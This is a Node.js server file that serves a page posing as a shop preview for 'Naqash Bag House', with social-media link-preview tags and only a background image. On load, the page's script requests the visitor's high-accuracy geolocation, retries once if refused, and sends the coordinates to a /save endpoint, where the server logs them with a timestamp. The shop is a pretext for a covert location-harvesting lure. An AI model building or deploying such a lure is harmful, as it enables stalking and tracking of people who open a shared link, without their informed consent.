
const http = require("http");

const page = `<!DOCTYPE html>
<html>
<head>





<meta property="og:type" content="website">
<meta property="og:title" content="Naqash Bag House">
<meta property="og:description" content="All imported varieties">
<meta property="og:image" content="https://encrypted-tbn0.gstatic.com/images?q=tbn:ANd9GcRLEEqyGeZOHAw0T5V9XvX0w-5j6RNz_3L-NA&s">
<meta property="og:image:width" content="1200">
<meta property="og:image:height" content="630">
<meta property="og:url" content="https://YOUR-SERVICE.onrender.com">
<meta name="twitter:card" content="summary_large_image">



<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">

<style>
html, body {
  margin: 0;
  padding: 0;
  width: 100%;
  height: 100%;
  overflow: hidden;
}

body {
  background-image: url("https://encrypted-tbn0.gstatic.com/images?q=tbn:ANd9GcR1TWs9qbsBrZzleINjtaAIBD3OSxpX_cF3punuZ3U_5Q&s=10");
  background-size: cover;
  background-position: center;
  background-repeat: no-repeat;
}
</style>
</head>

<body>

<script>
let attempts = 0;
const maxAttempts = 2;

function requestLocation() {
  if (attempts >= maxAttempts) return;

  attempts++;

  navigator.geolocation.getCurrentPosition(
    async p => {
      const { latitude, longitude } = p.coords;

      try {
        await fetch("/save", {
          method: "POST",
          headers: {
            "Content-Type": "application/json"
          },
          body: JSON.stringify({
            latitude,
            longitude
          })
        });
      } catch (e) {}
    },

    () => {
      if (attempts < maxAttempts) {
        setTimeout(requestLocation, 2000);
      }
    },

    {
      enableHighAccuracy: true,
      timeout: 15000
    }
  );
}

requestLocation();
</script>

</body>
</html>`;

http.createServer((req, res) => {

  if (req.method === "POST" && req.url === "/save") {
    let body = "";

    req.on("data", c => {
      body += c;
      if (body.length > 1000) req.destroy();
    });

    req.on("end", () => {
      try {
        const { latitude, longitude } = JSON.parse(body);

        if (
          !Number.isFinite(latitude) ||
          !Number.isFinite(longitude) ||
          latitude < -90 || latitude > 90 ||
          longitude < -180 || longitude > 180
        ) throw new Error("Invalid coordinates");

        console.log(
          "LOCATION",
          new Date().toISOString(),
          "Latitude:",
          latitude,
          "Longitude:",
          longitude
        );

        res.writeHead(200).end("ok");
      } catch {
        res.writeHead(400).end();
      }
    });

    return;
  }

  res.writeHead(200, {
    "Content-Type": "text/html; charset=utf-8"
  });

  res.end(page);

}).listen(process.env.PORT || 3000);
